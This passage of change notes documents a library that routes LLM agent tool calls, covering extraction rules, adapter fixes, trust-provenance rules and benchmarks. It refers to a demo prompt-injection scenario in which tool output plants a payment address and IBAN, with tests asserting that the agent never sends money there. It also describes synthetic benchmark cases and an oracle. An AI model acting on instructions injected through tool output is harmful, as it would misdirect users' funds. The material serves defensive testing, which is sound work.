- `by 5`, `at 3` and `um 5` without am/pm, `:mm`, `o'clock`, `Uhr` or `h`;
- `from 2 to 4` and `von 2 bis 4` without a suffix;
- `after 3` and `before 3`;
- a year-less `21.5.` in a `.`-decimal locale.

A group with any strong atom (`tomorrow at 5`) still claims. `between`, `zwischen` and `entre` are strong.

Year-less dotted dates follow these rules:
- They are never read inside a dotted run (`1.2.3`, `10.1.1.5`).
- In `en`, one that ends the text, or is followed by a capital or `!?)`, is a decimal and not a date.

#### §4.2.5 temporal additions (#9, #10, #11, #18, #19)

- **Zones.** A zone atom joins any group that carries times, including ISO date-times. ISO accepts fractional
  seconds. `UTC±H[:MM]`/`GMT±…` gives a fixed offset `UTC±HH:MM` and is read before clock times.
  `ZONE_ABBREVIATIONS` adds abbreviations, honoured only right after the time. An ambiguous one gives one glossed
  reading per zone: CST, IST, AST and MST.
- **Weekday plus week.** A weekday in a group with a week range (`Thursday next week`, `next week Tuesday`,
  `Thursday of this week`) is that weekday inside the week (`weekday:of_week`), and the week range is consumed. If
  the weekday is not inside the range, there is no point reading.
- **Dash ranges.** Ranges without a keyword need a suffix on the second hour: am/pm, `Uhr` or attached `h`, as in
  `4-6pm`, `9–11am` and `4pm-6pm`. With a mixed meridiem, when inheriting gives start ≥ end, the other meridiem is
  tried: `between 10 and 2pm` is 10:00–14:00. A matched range whose readings are all invalid still reserves its span
  (a `void` atom), so its end never becomes a point.
- **Midnight with an explicit date.** It gives the start of that day and its end
  (`clock:midnight:start`/`:end`, glossed). A start already in the past is dropped. Bare `midnight` keeps one reading.
- **de `Morgen`.** After `heute`, `gestern`, `jeden`, `am`, `den`, `morgen` and similar words, a capitalized
  `Morgen` is the morning (a day-part RANGE). After `Guten`, it is a greeting with no temporal meaning. Otherwise it
  is still tomorrow. The locale fields are `day_part_homographs`, `day_part_homograph_cues` and `greetings`.

#### §4.1 numbers and money (#3, #12, #13, #14, #21)

- `decimal_str` and `quantize_money` use a local context wide enough for any digit count. A 29+ digit number no
  longer raises. `run_extractors` also isolates each extractor per text: a failure yields no mentions and is recorded
  in `Mentions.failures`.
- Space-grouped thousands (`10 000`) are read in every locale, unless another digit group touches the run (phone
  numbers). Digits glued to an ISO currency code are read whole (`CHF1'250.50`).
- Magnitude suffixes and words multiply the number: `2k`, `$2M`, `1.5 million`, `3 Mio.`. Number words continue
  after scale words: `two thousand five hundred` is 2500 and `one hundred (and) twenty` is 120. de and fr get
  million and milliard scale words, and en gets billion.
- A minus sign directly before digits is kept (`-3`, `−18`). `5-10`, `A-3` and dates stay unsigned. Money also keeps
  `CHF -50` and `-CHF 50`.
- Money is never built from a fragment: another digit group or a scale word right next to the number drops it.
- `WORD_CODES` (ALL, AMD, BOB, CUP, CVE, GEL, MAD, MOP, PEN, PHP, SOS, TOP, TRY) make money only with a second money
  cue: a symbol or word on the other side, `.–`, or minor-unit decimals.
- Compound durations are summed in their smallest unit by one scanner, `numbers.duration_at`/`extend_duration`,
  which quantities and temporal offsets share. Examples: `1 hour 30 minutes`, `2 hours and 15 minutes`, `1h30`,
  `1h 30m` and `1:30 hours` are 90 or 135 minutes, and `in an hour and a half` is +90 min. Only hour, minute and
  second combine. Quantities covered by a longer quantity are dropped.

#### §4.3 `path@1` on path slots without a file index (#15)

A span slot tagged `path`/`file` uses `path@1`: `SpanResolver.normalizer_for` returns `path@1`, and
`span.path_candidates` normalizes values and drops escaping ones at pool time. Author values are exempt. In addition,
`normalize_path` rejects `~`, `$VAR`/`${VAR}`/`%VAR%` and `C:/` drive prefixes unless the value is `known`, meaning
present in a source.

#### §3.6 / §4.2.8.5 superlative ties (#17)

Items tied with the chosen item on the order attribute count as competitors:
`factor = q · ∏ beyond (1 − q_j) · ∏ tied (1 − q_j)`. The distribution stays ≤ 1. A tie at the extreme sets the flag
`tie` and adds a note. The pick among tied items follows value order, never retrieval order.

Open item for policy.py: `tie` could join `CONSISTENCY_FLAGS` so that the policy offers a menu. Today the low
factor already prevents execution.

#### §4.2.11 rung 3: perspective rewrite (#20)

`rewrite:perspective` variants are produced only for clauses that name no one but the recipient. A proper noun or a
registry anchor that is not a place, date or enum value blocks the variant ("Tom is sick and he can't come").

#### Resolvers and normalizers (#22, #24)

- `EnumResolver` subclasses `ChoiceResolver`. It keeps its own `pool`, `members`, `candidate` and `widen`, and
  inherits `questions` and `decode`. As a result, the hierarchy round decodes the hierarchy Choice rather than a
  merged bucket question, and an unasked enum slot records `enum@1`.
- `load_catalog` reads packaged files through `extract.catalogs.load_data`, so each file is parsed once.
- Author templates record `text.template@1`, which is `normalize_title` and is registered. `text@1` would add final
  punctuation. The docstring of `NORMALIZERS` no longer claims that `jt.verify` re-runs them.
- `ResolveContext.state` and `get_state` are kept as public extension conveniences for `register_resolver` users.
  The built-in resolvers do not read them.

### Edges (backends, adapters, proxy, eval, loop, CLI)

The regression tests are named after each item. None of these changes alters a golden fixture.

#### §7.2.4 pending handles are bound to the requester's scope (review #1)

Amends "§7.2.4 prefix key" and "§7.2.4 matching" (Shared plumbing):

- `adapters.pending.pending_scope(router, context)` is `sha256` of these parts of the effective context: `user`,
  `tz`, `locale`, `shareable`, `include_system`, its sources, and the router's tool names. Sources whose rows are
  given (registries, files) count by name plus content hash. Lazily fetched sources (`ToolSource`, MCP resources)
  count by name only: hashing them would fetch their rows (a tool call, which an async caller cannot make at that
  point, and a failure would cache an empty registry), and their hash changes with every refresh. `now` and the
  messages are left out: a wall-clock `now` would make every lookup miss, and the messages are the key itself.
- The prefix key is now `sha256(canonical([scope, *normalized messages[0..k]]))`. `prefix_key(messages)` without a
  scope keeps the old formula for hosts that call it directly.
- `remember(..., scope=)` stores a copy of the handle with `Pending.state["adapter_scope"] = scope`.
  `match_pending(..., scope=)` treats a handle stored under another scope as a miss, whether it was found by the
  prefix key or by a `pending_id` (explicit or echoed). The turn is then compiled afresh, which is still correct
  (§7.2.4), and the other requester's entry is neither consumed nor deleted.
- `decide_turn`/`adecide_turn` compute the scope themselves; a `scope=` argument overrides it.
- Consequence: when the rows of a given-rows source change between the card and the reply (for example the proxy's
  per-request `sources`), the prefix resume misses and costs one round.
- Not done, since it is outside this area: the defence-in-depth check in `Router._resume_flow`/`_click` that would
  refuse to reuse a live session whose context scope differs from the resume `ctx`. The adapter-level check covers
  every stateless path (`complete`, `wrap`, proxy, LangChain, Pydantic AI). A host calling `Router.resume` directly
  with another user's context is still unchecked. Open for the router owner.

#### §7.2.2 `tool_choice` on a resumed turn (review #8)

Amends "§7.2.2: `tool_choice` goes to the router unchanged". When a request answers a stored prompt,
`decide_turn`/`adecide_turn` resume it only if the request's `tool_choice` allows it:

- `auto` and `required` resume. A cancel under `required` still abstains: it is the user's explicit choice.
- A named choice resumes only when it names the pending tool (`Pending.state["tool"]`, else `Pending.call.name`).
- `none` never resumes.

When a request declines the resume, the turn is decided fresh with its `tool_choice` (`none` abstains with no Jev
call), and the handle stays stored so that a later request that allows it can still resume. An invalid
`tool_choice` raises `ValueError` on this path too, the same as on a fresh decide.

#### §7.2.1 async client detection (review #2)

Amends "§7.2.1 `wrap`". A client is treated as async when `chat.completions.create` is a coroutine function after
`inspect.unwrap`, or when the completions class name starts with `Async`. `is_async=` still overrides. The openai
SDK's `AsyncCompletions.create` is wrapped in a sync `functools.wraps` decorator (`required_args`), so the old check
found `AsyncOpenAI` to be sync.

#### §6.5 concurrent resumes and executions (review #3)

Amends "§6.5 idempotency". The Agent's guarantee now holds for concurrent calls too: `asyncio.gather` of two
`aresume` calls, or two threads calling `resume`.

- A resume claims `resume:<pending id>` before its first effect, and an execution claims `key:<idempotency key>`
  before it invokes the executor. Claims are `concurrent.futures.Future`s under a `threading.Lock`.
- A second caller waits for the claim (a `_Wait` effect: `await asyncio.wrap_future` in async code, blocking in
  sync code) and then replays: the first `LoopResult` for a resume, or the stored observation (0 attempts) for a
  key.
- A sync resume that would block the event loop that holds the claim raises `RuntimeError` and points to
  `aresume`, instead of deadlocking.
- The drivers close the flow on any exception, so claims are released at once and not left for garbage collection.

#### §6.4 a coreference binding never launders trust (review #5)

Amends "§6.4 entity store":

- `pin_call` takes the origin from the trace channel, except that a `history` binding whose `prov.entity` names a
  stored entity keeps that entity's origin. A `tool_output` value bound through coreference in a read-tier call
  therefore stays `tool_output` and remains `channel_blocked` for external identity slots (§3.4.2, I2).
- `EntityStore.add` still keeps "the most trusted origin seen". The exception is a `history`-origin sighting (an
  assistant mention, or a coreference pin whose entity is gone): it never raises the trust of an entity whose origin
  is less trusted than `history`.

#### §8.2 HTTP backend client lifetime and retry hints (reviews #6, #7, #10)

New (not recorded before):

- The sync `httpx.Client` is created once, behind a double-checked `threading.Lock`, even when concurrent split
  calls ask for it together. `close()` swaps it out under the same lock.
- Async clients are kept one per live event loop as `id(loop) → (loop, client)`. Each call first drops the clients of
  closed loops. They cannot be closed any more, because closing needs their loop; their sockets are freed at garbage
  collection. `aclose()` closes the running loop's client, drops closed loops' clients, and leaves clients of loops
  still running in other threads to those loops. It never awaits a client of a closed loop, so
  `async with backend:` no longer raises `Event loop is closed`.
- `retry_after()` ignores a hint that is not a finite number (`inf`, `1e400`, `nan`) and uses backoff instead.
- A hint above `max_retry_wait` is not waited in-process. `max_retry_wait` is a new constructor option; its default
  is `DEFAULT_MAX_RETRY_WAIT = 10 s`. The response is parsed at once and the typed error carries the hint
  (`JevRateLimited.retry_after`), so the router fails closed (P0) and the caller decides whether to wait. The same
  applies on the async path, where `asyncio.sleep(inf)` used to hang.

#### §7.2.4 proxy error mapping (review #11)

Amends "§7.2.4 error mapping" and the Proxy section.

The following checks run before any Jev call, with the new codes:

- `messages` must parse (`context.parse_messages`). A non-object message or an unknown role (the legacy
  `function` role) gets 400 `invalid_messages`.
- `tool_choice` must parse against the request's tools (`plan.parse_tool_choice`). An unknown name, an unknown
  string, or the `allowed_tools` form gets 400 `jevtools_bad_tool_choice`.
- Both are handled like a bad tool: with `fallback_llm` configured the request is forwarded, with reason
  `bad_request`.

Other changes:

- `merge_context` raises `TypeError` for an override that is neither a `Context` nor a mapping. The proxy maps it to
  400 `jevtools_bad_context`; it used to be an uncaught `AttributeError` and a plain-text 500.
- `decision_error`: a P0 decision whose calls were all answered, with no call error recorded, failed while decoding
  the answers (a missing answer, a wrong type, a Noul outside [0, 1]). It maps to 502 `jev_protocol_error`, as the
  table already says for `JevProtocolError`, and not to 503. The router does not record that failure in the trace,
  so the adapter infers it.

#### §7.5 CLI (review #12)

`load_trace` and `load_context` raise `JevtoolsError` ("expected a trace/context object") when the document is not a
JSON object. `explain`/`verify` then print `jevtools <cmd>: …` and exit 1 instead of a traceback.

#### §7.2.5 Pydantic AI: prompts under structured output; streaming (reviews #4, #13)

Extends the Pydantic AI section:

- When the prepared parameters have `allow_text_output = False` (for example `output_type=SomeModel`), a decision
  that is not a call raises `JevPromptRequired` (a subclass of `pydantic_ai.exceptions.AgentRunError`) and does not
  answer text. This covers a confirm, a clarify, an abstain, and a finished loop without an elected output.
  Answering text would make pydantic-ai reject it, re-decide the same turn with a second paid Jev round, and then
  raise `UnexpectedModelBehavior`.
- The exception carries `decision`, `text` (the prompt), `pending_id`, `doc`, and `messages`, which is the history
  plus the prompt as a `ModelResponse`. `agent.run(reply, message_history=exc.messages)` resumes the prompt, and a
  click costs no Jev call.
- `output_type=[SomeModel, str]` still answers prompts as text. A `text_model` abstain handoff is unchanged.
- `JevModel.request_stream` is implemented. It decides like `request` and replays the `ModelResponse` as one
  streamed message: a text delta per text part and a tool-call event per call, with usage, provider details and
  finish reason copied. A `text_model` handoff is requested without streaming and then replayed.
  `agent.run_stream` and `run_stream_events` now work.

#### §7.2.3 LangChain `with_structured_output` (review #9)

Extends the LangChain section:

- When `bind_tools` receives `ls_structured_output_format`, as `with_structured_output` passes it, each schema tool
  is declared `x-jev.risk: read` (`adapters._router.as_output_tool`, using the same `OUTPUT_TOOL_XJEV` constant as
  Pydantic AI, which now lives in `adapters._router`).
- A schema that already declares a `risk`, in the function's or the parameters' `x-jev`, is left as is.
- Without this, the schema's name fell to the fail-safe external tier, whose `authorized` gate and confirm band
  turned a confident extraction into a prompt, and the parser returned `None`.

#### §11.1 source paths inside a context file (review #14)

Amends "§11.1 files". `context`/`catalog` paths still resolve against the JSONL file's directory. Relative source
paths inside a context file (`path`, `rows_file`, `paths_file`) now resolve against that context file's directory,
as `jevtools verify --context` and the golden replay already do. An inline context document keeps resolving against
the dataset directory. The golden contexts (`rows_file: "../fixtures/contacts.json"`) now load from any dataset.
Open: README (Tuning) and SPEC §11.1 do not say this yet.

#### §7.1 / §6.5 one implementation of MCP result handling (review #15)

Amends "§7.1 MCP":

- `adapters.mcp.result_content(result)` is `sources.toolsource.result_data(result)`: `structuredContent`, else the
  text blocks joined, parsed as JSON when they are JSON, with non-text blocks left out. This is exactly the
  observation's content.
- `adapters.mcp.is_error` and `loop._normalize_result` share `loop.mcp_is_error` (`get_any(result, "isError",
  "is_error")`). The first key present wins, so `{"isError": false, "is_error": true}` is no longer an error in the
  loop.
- Still open: `sources/toolsource.py:337` has the same one-liner inline. It cannot import `loop`, so it is left for
  the sources owner.

#### §6.3 observation entities use the shared extractors (review #16)

Amends "§6.3 observations":

- Emails, URLs, UUIDs and IPv4 addresses in observation text come from `extract.patterns.extract`. Invalid IPv4
  addresses such as `999.300.1.2` are no longer entities, and a URL's span now excludes the trailing punctuation
  that is cut from its text.
- Money matches any ISO 4217 code from the currency catalog, except `extract.money.WORD_CODES` (`TOP 10` is not
  money), or a symbol from `extract.money.SYMBOLS` (which adds `₣` → CHF). The value format is unchanged
  (`"4820.00 CHF"`). Observations therefore recognise more amounts (CZK, …).
- Swiss `Fr. 4'820.–` and currency words are still recognised only request-side. Moving the loop to
  `numbers.extract` + `money.extract` needs tokens and a locale, and was left out while the extract area changes.

#### Shared sync bridge (review #17)

Additive, cross-area: `jevtools._compat.run_sync(value, hint)`. It returns a non-awaitable unchanged, runs an
awaitable with `asyncio.run`, and inside a running loop closes a coroutine and raises `RuntimeError(hint)`.
`loop.Agent` uses it; `_sync_value`/`_awaited` are gone. Still open for the sources owner: `toolsource._await_now` +
`_wrap`, `sources.mcp._run` + `_wrap`, and the inline copy in `Provider.candidates` + `_await`. Each should become
`run_sync(..., <its current message>)`.

#### Tuning uses the policy's hysteresis test (review #18)

"Thresholds reproduce the policy's hysteresis test exactly" now holds by construction. `eval.tuning` calls
`policy._clears` (imported as `clears`) and imports `policy._EPS`; its copy is gone. A public alias
(`policy.clears`) would be cleaner; that is left to the policy owner.

### Documentation and tests (README, docs, examples, tests)

Regression tests: `tests/docs/test_docs.py`, `tests/adapters/test_extras.py`,
`tests/adapters/test_mcp.py::test_call_decision_on_a_real_in_memory_server`, `tests/loop/test_support.py`, the
`response_shape` parametrization of `tests/adapters/test_openai.py` and the live suite `tests/live/test_live.py`.

#### Extra lower bounds match what the adapters call (#1)

Extends the `pyproject.toml` bullet of "Documentation and final merge":

- `mcp = ["mcp>=1.19"]` (was `>=1.10`). `adapters.mcp.call_decision` always passes `meta={"jevtools/idempotency_key":
  …}`, and `ClientSession.call_tool` accepts `meta` from 1.19.0 on; 1.10.0 to 1.18.0 raise `TypeError` on the first
  executed call. Checked in scratch venvs with the README MCP snippet on a FastMCP in-memory server (1.18.0 fails,
  1.19.0 and 1.20.0 pass).
- `pydantic-ai = ["pydantic-ai-slim>=1.0.13,<2"]` (was `>=1.0`). `JevModel.request` calls `Model.prepare_request`,
  present from 1.0.13 on (1.0.0 to 1.0.12: `AttributeError`). Checked with the README Pydantic AI snippet (1.0.0,
  1.0.8 and 1.0.12 fail, 1.0.13 to 1.0.18 pass; opentelemetry-api pinned to 1.30.0, since pydantic-ai-slim 1.0.x does
  not import against opentelemetry-api ≥ 1.37).
- `tests/adapters/test_extras.py` pins both bounds (the last broken version is excluded, the first working one
  admitted); the adapter tests use duck-typed fakes, so the suite never exercises a lower bound otherwise.
  `test_mcp.py::test_call_decision_on_a_real_in_memory_server` runs `call_decision` on a real mcp 2.x `ClientSession`
  and checks that the key reaches the server in `_meta`.
- Not changed (outside this area): `call_decision` could degrade like the Agent loop does (`loop.py`: pass `meta`
  only when `accepts_keyword(call_tool, "meta")`). With the raised bound it is no longer needed for supported
  installs.

#### The `dev` extra installs the OpenAI SDK; the `wrap` tests cover both response shapes (#5)

Extends "OpenAI (`adapters/openai.py`)":

- `wrap` returns `openai.types.chat.ChatCompletion`/`ChatCompletionChunk` when the SDK imports and an `AttrDict`
  otherwise (unchanged). `test_wrap_intercepts_its_model` and `test_wrap_streams_two_chunks` subscripted the response
  (`resp["usage"]…`), which only the `AttrDict` supports, so they failed whenever `openai` was installed. They now use
  attribute access and `model_dump()`, and run twice through the `response_shape` fixture: `attrdict` hides the SDK
  (`sys.modules["openai.types.chat"] = None`), `sdk` needs it (`importorskip`).
- `dev = [..., "openai"]`, so a checkout's `uv pip install -e ".[all,dev]"` tests the shape users of
  `wrap(OpenAI(), …)` get. (The repository venv predates this and has no `openai`; the `sdk` cases skip there.)

#### §10.7 live suite: `tests/live` (#4)

New (the suite did not exist; README "Development", `docs/ARCHITECTURE.md` and the `live` marker promised it,
and `pytest -m live` with a key deselected everything and exited 5):

- `tests/live/test_live.py`, marked `live`, skipped without a key by the existing gate in `tests/conftest.py`. The
  `backend` fixture is parametrized over the three HTTP backends; each runs when its own key is set (TypeSafe:
  `TYPESAFE_API_KEY`; OpenRouter System One and Decisions: `OPENROUTER_API_KEY`) and skips otherwise.
- Per backend: the conformance probe (limits file written to a temporary path, never the developer's cache), R1–R5
  and R7 in turn mode over `jevtools.demo.demo_router`, R6 as an `Agent` loop over the fake demo `Workspace`, and a
  cassette record → replay round trip; plus one R1 decision through `jt.backends.auto()`.
- Assertions are invariants only: `jt.verify` with catalog and context (values, channels, composition, policy, ballot
  rebuild), `C ≤ W`, tool calls only on execute, `jsonschema`-valid arguments, a critical call only after a click, and
  in R6 no transfer and nothing sent to the injected address or IBAN. Never probabilities, rules or outcomes.
- Deviation from §10.7: E2/E3/E4 run as the probe's smoke items only (their numbers are recorded in the report, not
  asserted); cassettes are recorded to a temporary file and replayed, not kept; drift of `answers.model` is not
  flagged. The suite was checked offline by routing every `HTTPBackend` through an `httpx.MockTransport` answered by
  the `LexicalSimulator` (31 passed with both keys set, 21 passed and 10 skipped with only `OPENROUTER_API_KEY`); it
  has not run against live Jev.
- `tests/docs/test_docs.py::test_live_marker_selects_a_live_suite_per_backend` collects `-m live` in a subprocess
  with a dummy key and requires a probe test per backend.

#### `tests/loop/support.py` re-exports the demo world (#3)

Supersedes the remark in "Examples and the demo world" (the R6 step scripts duplicating `tests/loop/support.py`,
updated in place) and the first sentence of the "Open cleanups" bullet in "Documentation and final merge" (removed):

- `tests/loop/support.py` keeps only `r6_agent` and `r6_messages`. `Workspace`, `INV_2291`, `FINANCE`,
  `INJECTED_ADDRESS`, `INJECTED_IBAN`, `INJECTION`, `INVOICE_TEXT` and `R6_REQUEST` come from
  `jevtools.demo.scenario`; `R6_MEMBERS`, `R6_STEP2`, `observations_of`, `member_answers`, `r6_step1` and `r6_script`
  from `jevtools.demo.scripts`. `__all__` is unchanged, so the loop tests import as before. The private copies had
  drifted (`get_weather` returned 17 in every unit; `member_answers` asserted on non-object instructions); no test
  depended on either. `tests/loop/test_support.py` pins that the names are the demo objects.
- Still open (outside this area): `jevtools/demo/scripts.py` defines its own `R6_REQUEST` string next to
  `scenario.R6_REQUEST`; it could import it as it imports `FINANCE`. `test_support.py` pins that the two are equal.

#### Documentation fixes (#2, #6, #7)

Extends "Documentation and final merge":

- Install commands name the git source everywhere, since the package is not on PyPI and the name is unclaimed there:
  `examples/proxy/README.md` now says `pip install "jevtools[serve] @ git+https://github.com/umatter/jevtools"` (or
  `uv pip install -e ".[serve]"` in a checkout). `tests/docs` fails on any bare-name `pip install`/`uv add` of
  jevtools in a Markdown file. The bare-name hints in runtime errors (`cli.py`, `serve/app.py`, the adapters…) stay:
  they fire only when jevtools is installed, and pip then resolves the extra against the installed distribution.
- The README headline no longer calls the composed confidence "calibrated": C is W, Π or min(L, J) by tier (§3.7.3)
  and becomes a calibrated probability only after `jevtools tune --calibrate` fits a calibrator; until then every
  Decision reports `confidence.calibrated == False`. "Jev returns calibrated probabilities" (per question) stays.
- The README CLI row of `jevtools probe` gives the counts recorded under "Conformance probe": 19 requests, 16 with
  `--no-smoke`, more when a rejected size is halved, plus `GET /v1/models` on TypeSafe, up to 400 questions and
  8,000-character fields. SPEC §8.7 still says "about 12 calls"; the deviation stays recorded here.
- README "MCP" and "Pydantic AI" name the minimum versions (mcp ≥ 1.19, pydantic-ai-slim ≥ 1.0.13).

### Merge of the review fixes

- **Golden fixtures regenerated without a spec version bump.** `jevtools fixtures --update` rewrote 8 files, all
  traces: `R2`, `R2-no-history`, `R2-click` (`trace.json`, `trace_1.json`), `R6` (`trace.json`, `trace_2.json`),
  `R6-step2` and `422-isolation`. A structural diff against the previous files shows exactly one change per file,
  `bindings.body.normalizer`: `"text@1"` → `"text.template@1"` (resolvers #24: the author-template body was always
  normalized by `normalize_title`, so the old record named the wrong normalizer). No `ballot.json`, request,
  response or `decision.json` changed. This deviates from §10.2 ("regenerated only … together with a spec version
  bump"): the fix corrects what the trace records about an unchanged computation, so `SPEC_VERSION` stays
  `jevtools/0.1`. A port that reproduces the old string should switch to `text.template@1`.
- Examples 01–08 were run with `--backend scripted` and `--backend sim` before and after the review fixes; the
  printed output is identical (trace ids aside). Under `sim`, example 06 step 1 reads
  `finance/invoices/outgoing/2026-09-18_INV-0412_to_ACME.pdf`, which the fake workspace does not hold, and gets an
  error observation; this predates the review and is a simulator limitation (a lexical double), not a regression.
  The proxy example ran under `jevtools serve` on the simulator with the real OpenAI SDK client.
- Still open after the review, collected from the entries above:
  - `adapters/pending.py` could forget a handle when resuming it raises (engine #12 backstop);
  - sources: `toolsource._await_now`/`_wrap`, `sources.mcp._run`/`_wrap` and `Provider.candidates` still carry
    their own sync bridge (should use `_compat.run_sync`), and `toolsource.py` checks `isError` inline;
  - small cleanups: a public `policy.clears`; `tie` in `policy.CONSISTENCY_FLAGS`; `Mentions.failures` as a trace
    note; a public `context.utc_offset`; the remaining truncation and join helper copies (`loop._truncate`,
    `prompts._short`, `templates.first_sentence`, `probe._short`, `templates.quote_list`); the unused
    `Pool.by_label`; `demo/scripts.py`'s own `R6_REQUEST`; the optional `accepts_keyword` guard in
    `adapters.mcp.call_decision`; README (Tuning) and SPEC §11.1 on source paths inside a context file;
  - `jt.verify` does not re-run normalizers.

### Closing the trust follow-ups

- §3.4.2 unknown history origins: a `history` candidate whose origin is unknown (`None`, or `history` itself: an
  untraced assistant-turn or entity-store value) inherits the trust of `tool_output`
  (`candidates.history_origin_of`). `Candidate.effective_channel` and `admits()` both use it, so such a value never
  reaches a slot that bars tool output (external identity slots: "history, trusted origin only"), and where it is
  admitted (content) it counts as untrusted. `kinds.common.trace_history` seeds its untrusted set from *known*
  untrusted provenance only, so untraced copies are still traced (user, registry) before this default applies.
- §3.5.7 option channels: `BallotOption.from_candidate` records the candidate's effective channel, the trust the value
  carries, and keeps the channel it arrived through in `prov["via"]` (only when they differ). The policy's
  `tool_output`/`generated` caps and the I2 check therefore see a repeated tool-output value for what it is. No
  golden case has such a candidate, so no fixture changed.
- §14 secrets in templates: `kinds/text.py::_profile_inputs` excludes `plan.secret_user_fields`, like the state does.
- §3.8.5 resume scope: `Router.resume(..., context=...)` raises `PendingScopeError` when the given context's
  requester identity (`Context.requester_sha256`: user profile, `shareable`, `include_system`, source names; not the
  clock, messages, time zone or source contents, so the TOCTOU re-check after a registry change still resumes)
  differs from the live decision's. Without a context, a live handle now resumes in the context of the decision that
  raised it rather than the router default.
- §7.2.4 proxy: `POST /v1/chat/completions` requires `Content-Type: application/json` (415 `unsupported_media_type`
  otherwise), so a cross-origin "simple" browser POST cannot trigger Jev calls on a local proxy.
- Regression tests: `tests/unit/test_trust_followups.py`, `tests/serve/test_app.py`.

## BFCL benchmark

- Scope: the single-turn Python categories of BFCL v4. `parallel*` categories can be run (`--categories all`) but
  score 0 by construction (one call per turn; `ext.parallel` is not implemented). Java/JavaScript (BFCL converts
  their string-typed values with language converters), multi-turn, memory and web-search categories are out of
  scope.
- Scoring ports BFCL's `ast_checker` for Python (string standardization, `int` for `float`, one level of nested
  type checks, dict and list-of-dict values; irrelevance = no call, relevance = any call). Two views are reported:
  *strict* (only `execute` emits a call) and *proposal* (the proposed call counts unless the outcome is
  abstain/refuse), because BFCL has no notion of confirm or clarify.
- The oracle (`bench/oracle.py`) answers from the round-1 Ballot and pools compiled with the router's own inputs.
  Questions it cannot map (follow-up rounds) get an uncertain answer and are listed in `OracleBackend.unknown`.
  Choice: the first option BFCL would accept, else `NOT_STATED` when omitting (or the default) is acceptable, else
  `NONE_OF_THESE`. Nouls: accept/item/member by acceptability, flags by the expected boolean, `authorized`/
  `present` yes, `more`/`done_after` no. For `live_relevance` (any call is right) it elects the first real tool.
- Every non-oracle run also decides each case with the oracle first, to report the case's ceiling and coverage next
  to the live result ("within ceiling" isolates the model's judgment from extractor coverage).
- BFCL tools get `x-jev.risk = "read"` by default (`--risk infer` keeps the inferred tier): they are side-effect
  free, and their names mostly fall through the verb table to the fail-safe external tier.
- The clock is fixed at 2026-09-25 10:00 UTC; BFCL answers with relative dates assume other dates and are misses
  either way.
- Found and fixed while building it (with regression tests): a fractional amount crashed an integer money slot
  (`kinds/money.py` now drops values the schema cannot hold at pool time); a text candidate over `accept_max` made
  the pre-send validator reject the ballot (`kinds/text.py` no longer nominates it); list items were emitted in
  canonical label order (the neutral option order on the ballot) instead of mention order (§4.3), now fixed in
  `kinds/listing.py`.
- Known inference issue surfaced by the bench (not changed): an integer described with "total" is inferred as
  money (§3.3.1 row 6), e.g. BFCL's `panelArea` ("The total solar panel area"). The pool still holds the stated
  numbers, so the effect is limited to money-style normalization.


## App-domain benchmark and the good-fit fixes

- Scope: jevtools is positioned for assistants and agents over an app's own data (arguments come from the user's
  words, the app's registries and closed sets). `jevtools bench app` measures exactly that: six synthetic domains
  (inbox, crm, banking, workspace, helpdesk, research), 99 cases in the §11.1 format, so each `cases.jsonl` is also a
  `jevtools eval` dataset. Data is generated deterministically (`python -m jevtools.bench.app._generate [--check]`)
  and shipped in the wheel. Scoring is the eval harness's (`score_decision`): allowed outcome plus, for a shown call,
  the gold call. BFCL stays as the stress test outside the fit.
- The oracle serves both benches through a `GoldView` (`BfclGold`, `EvalGold`). §11.1 gold names only some
  arguments; the others are `ANY` (any non-empty value, or none). For a clarify-only gold whose `accepted` lists
  several values, the oracle spreads its mass evenly over the matching options (a genuine ambiguity), so the
  policy's menu path is exercised. It answers the joint question (critical tier, §3.7) with the combination whose
  every value is acceptable, and `member` Nouls (superlatives, §4.2.8) by the member's own value.
- Oracle confidence 0.94 → 0.99 (`P_TOP`, `P_YES`; `P_NO` 0.04 → 0.01): under the critical tier's Łukasiewicz
  bound six factors at 0.94 give L = 0.665 < 0.80, so a perfect judge could never reach a confirm card for a
  transfer. BFCL (read tier, W) is unaffected in its ceiling; its strict column moves by up to 0.8 points
  (docs/BENCH.md has the rerun).
- §4.2.7 identifiers: typed IDs are how people name records in apps, and the token rules never matched them
  (`D-1017` is `D`, `-`, `1017`; the words are too short, the number is not a word). A token with a digit that
  equals the key or a whole `match` value anchors the row exactly. A bare number counts only after a cue (`#`, the
  source's item noun as in "ticket 1100", `number`/`no`/`nr`/`id`/`ref`): without one, "Transfer 200 …" would anchor
  an account whose id is 200. With ≥ 3 digits it also matches keys ending in it (score 0.9, `how = "number"`).
  Words inside a matched identifier make no anchors, otherwise `INC` anchored all 48 tickets.
- §4.2.6 `code` extractor: identifier-like tokens (a letter plus a digit or `_`, or a file name with an extension)
  become span candidates for generic strings (role default) and on request (`x-jev.extract: ["code"]`). Code
  mentions are weak (never claim), so `300K` stays a quantity and `3pm` a time. Side effect on BFCL: `y=x^2` is now
  nominated (BFCL equates `^` and `**`); the case then fails BFCL's nested float check on `[1, 3]`, so its
  attribution moved from `value_not_nominated` to `wrong_call` (test updated).
- §4.2.6 naming cues: "a deal called data platform phase 2" had no candidate for the title. The name after
  `called/named/titled/entitled` (and de/fr forms) becomes a `quote` mention, up to punctuation (glued punctuation
  such as `notes_old.txt` stays), a preposition or a conjunction, at most 8 tokens.
- §4.2.5 year-less dates: "since September 1" said on 24 September gave only 2027-09-01. A named-month date
  without a year now also offers the past occurrence once this year's date has passed; the gloss says "23 days
  ago" / "in 342 days" and Jev chooses. A date still to come this year keeps one reading (so "on 29 September"
  and future-looking requests are unchanged). Numeric dates (`9/1`, `1.9.`) are unchanged: they already carry
  D/M-M/D readings.
- §3.8.3 `confirm_margin` (new, 0.20): with the oracle's split, "Give the Initech deal to Jonas" (two reps named
  Jonas) produced a write-tier confirm card for one of them, because Π = 0.495·… cleared the 0.45 confirm
  threshold. A card that presents a coin flip between two identities is a guess with a button. In the confirm band,
  an identity slot whose top two real values are closer than 0.20 now routes to the menu (`P9.<tier>.ambiguous`,
  reason `margin`). The execute band is unaffected (its thresholds already imply a margin ≥ 0.20), and cosmetic or
  content slots are not checked.
- §3.7.4 call MAP rivals: an infeasible transfer ("50,000 from a 12,500 account") gave `Q = 0` for
  `transfer_funds`, so `t_S` became `freeze_card` at P = 0.002 and P5 offered "transfer or freeze my card?". Only
  `t*` and tools with `P(t) ≥ 0.10` (`CALL_MAP_MIN_P`) now compete for `t_S`; the infeasible call reaches P8
  (`infeasible` → clarify on the flagged slot). R7's trace changed only in its `call_map` field (a sentinel was
  chosen, so no flag was ever raised).
- `clarify_useful` counts only menus that offer tools or values of an argument the gold names (a menu asking for
  the missing account in "Send 300 to Anna" cannot contain a gold payee).
